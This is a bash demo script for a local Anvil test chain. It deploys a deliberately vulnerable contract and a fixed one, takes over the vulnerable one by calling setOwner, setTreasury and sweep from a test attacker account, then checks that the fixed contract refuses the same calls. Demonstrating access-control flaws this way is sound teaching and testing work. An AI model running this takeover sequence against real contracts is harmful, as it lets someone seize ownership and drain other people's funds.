#!/usr/bin/env bash
# Live takeover demo on local Anvil only. Start "anvil" in another terminal first.
set -euo pipefail
cd "$(dirname "$0")/.."
export ETH_RPC_URL=http://127.0.0.1:8545
OWNER=0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266    # Anvil account 0
ATTACKER=0x3C44CdDdB6a900fa2b585dd299e03d12FA4293BC # Anvil account 2

OUT=$(forge script script/DeployConfig.s.sol --rpc-url "$ETH_RPC_URL" --broadcast --unlocked --sender "$OWNER")
BAD=$(echo "$OUT" | awk '/VulnerableConfig deployed/{print $NF}')
GOOD=$(echo "$OUT" | awk '/SafeConfig deployed/{print $NF}')

send() { cast send "$@" --from "$ATTACKER" --unlocked > /dev/null; }

echo "== Contrat vulnérable"
send "$BAD" "setOwner(address)" "$ATTACKER"
send "$BAD" "setTreasury(address)" "$ATTACKER"
send "$BAD" "sweep()"
echo "Propriétaire : $(cast call "$BAD" "owner()(address)")"
echo "Solde restant : $(cast balance "$BAD" --ether) ETH"

echo "== Contrat corrigé"
if send "$GOOD" "setTreasury(address)" "$ATTACKER" 2>/dev/null; then
    echo "ERREUR : l'attaque a réussi"
    exit 1
fi
echo "Attaque refusée. Solde intact : $(cast balance "$GOOD" --ether) ETH"
